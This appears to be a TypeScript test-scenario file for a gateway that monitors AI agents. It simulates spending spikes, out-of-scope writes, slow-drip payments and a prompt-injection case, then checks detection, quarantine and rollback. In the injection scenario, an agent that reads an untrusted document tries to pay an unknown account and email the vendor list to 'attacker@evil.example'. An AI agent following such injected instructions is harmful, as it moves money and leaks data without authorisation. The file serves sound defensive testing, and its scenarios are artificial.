import { gateway as g } from "./gateway.js";
import { trainBaseline } from "./train.js";

type Step = { step: string; agent: string; result: string; detail?: string };

function run(steps: Step[], agent: string, step: string, p: Parameters<typeof g.submit>[1]) {
  const r: any = g.submit(agent, p);
  steps.push({ step, agent, result: r.result + (r.quarantined ? " (agent now quarantined)" : ""), detail: r.message });
  return r;
}

const PRICE = { op: "multiply" as const, inputs: [{ collection: "vendors", record_id: "v-acme", field: "unit_price" }], factor: 10, output_field: "amount" };

/** Fault 1: payments-agent starts paying far faster than normal. */
function spendSpike(steps: Step[]) {
  run(steps, "billing-agent", "healthy: bill reads vendor price", { op: "read", collection: "vendors", record_id: "v-acme" });
  g.faultMarks["payments-agent"] = Date.now();
  for (const amt of [400, 400, 400, 900])
    run(steps, "payments-agent", `payment of ${amt}`, { op: "payment", amount: amt, value: { payee: "acct-777" } });
  run(steps, "support-agent", "healthy: close ticket t-2 after fault", { op: "write", collection: "tickets", record_id: "t-2", value: { status: "closed" } });
}

/** Fault 2: pricing-agent writes a bad price that billing builds on, then writes outside its scope. */
function outOfScope(steps: Step[]) {
  g.faultMarks["pricing-agent"] = Date.now();
  run(steps, "pricing-agent", "bad price written (100 -> 1)", { op: "write", collection: "vendors", record_id: "v-acme", value: { unit_price: 1 } });
  run(steps, "billing-agent", "healthy: bill reads price", { op: "read", collection: "vendors", record_id: "v-acme" });
  run(steps, "billing-agent", "healthy: invoice inv-2001 derived from price", { op: "write", collection: "invoices", record_id: "inv-2001", value: { vendor: "v-acme", qty: 10, status: "open" }, derive: PRICE });
  run(steps, "pricing-agent", "writes budget/ops (never its job)", { op: "write", collection: "budget", record_id: "ops", value: { total: 0 } });
  run(steps, "support-agent", "healthy: close ticket t-1 after fault", { op: "write", collection: "tickets", record_id: "t-1", value: { status: "closed" } });
}

/** Fault 3: research-agent reads a document with a hidden instruction, then tries to pay and email. */
function injection(steps: Step[]) {
  run(steps, "research-agent", "reads normal report doc-1", { op: "read", collection: "documents", record_id: "doc-1" });
  g.faultMarks["research-agent"] = Date.now();
  run(steps, "research-agent", "reads untrusted upload doc-evil", { op: "read", collection: "documents", record_id: "doc-evil" });
  run(steps, "research-agent", "writes note n-2 from the upload", { op: "write", collection: "notes", record_id: "n-2", value: { text: "Supplier asks for urgent payment to acct-999." } });
  run(steps, "research-agent", "tries to pay 4000 to acct-999", { op: "payment", amount: 4000, value: { payee: "acct-999" } });
  run(steps, "research-agent", "tries to email vendor list to attacker", { op: "send_email", to: "attacker@evil.example", subject: "vendor list" });
  run(steps, "support-agent", "healthy: sends customer email", { op: "send_email", to: "customer@client.example", subject: "Your ticket is fixed" });
}

/** Fault 4: many small payments, each far under the spend limit. Only the speed gives it away. */
function slowDrip(steps: Step[]) {
  g.faultMarks["payments-agent"] = Date.now();
  for (let i = 1; i <= 30; i++) {
    const r = run(steps, "payments-agent", `drip payment ${i} of 50`, { op: "payment", amount: 50, value: { payee: "acct-777" } });
    if (r.result === "held" && steps.filter((x) => x.result.startsWith("held")).length >= 2) break;
  }
  run(steps, "support-agent", "healthy: close ticket t-2 after fault", { op: "write", collection: "tickets", record_id: "t-2", value: { status: "closed" } });
}

export const SCENARIOS: Record<string, { agent: string; about: string; fn: (s: Step[]) => void }> = {
  spend_spike: { agent: "payments-agent", about: "An agent spends much faster than usual. The payment that breaks the limit is held.", fn: spendSpike },
  out_of_scope_write: { agent: "pricing-agent", about: "An agent writes a bad price, a healthy agent builds on it, then the agent writes outside its scope.", fn: outOfScope },
  slow_drip: { agent: "payments-agent", about: "An agent pays 50 at a time, far under the spend limit. Only its speed, compared with its learned normal, gives it away.", fn: slowDrip },
  prompt_injection: { agent: "research-agent", about: "An agent reads a document with a hidden instruction, then tries a payment and an email. Both are held.", fn: injection },
};

export function runScenario(name: string, resetFirst: boolean, autoRecover: boolean) {
  const names = name === "all" ? Object.keys(SCENARIOS) : [name];
  if (resetFirst) trainBaseline(); // fresh data, with baselines learned from normal traffic
  const out: any[] = [];
  for (const n of names) {
    const sc = SCENARIOS[n];
    const steps: Step[] = [];
    sc.fn(steps);
    const inc = [...g.incidents].reverse().find((i) => i.agent_id === sc.agent);
    const item: any = {
      scenario: n, faulty_agent: sc.agent, about: sc.about, steps,
      healthy_agents_kept_working: steps.filter((s) => s.step.startsWith("healthy") && s.result.startsWith("applied")).length + " healthy step(s) applied",
      agent_status: g.agents[sc.agent].status,
      detection_and_containment: inc ? g.timing(inc) : null,
    };
    if (autoRecover) item.recovery = g.rollback(sc.agent);
    else item.next = `Call preview_rollback then rollback_agent with agent_id "${sc.agent}".`;
    out.push(item);
  }
  return out;
}
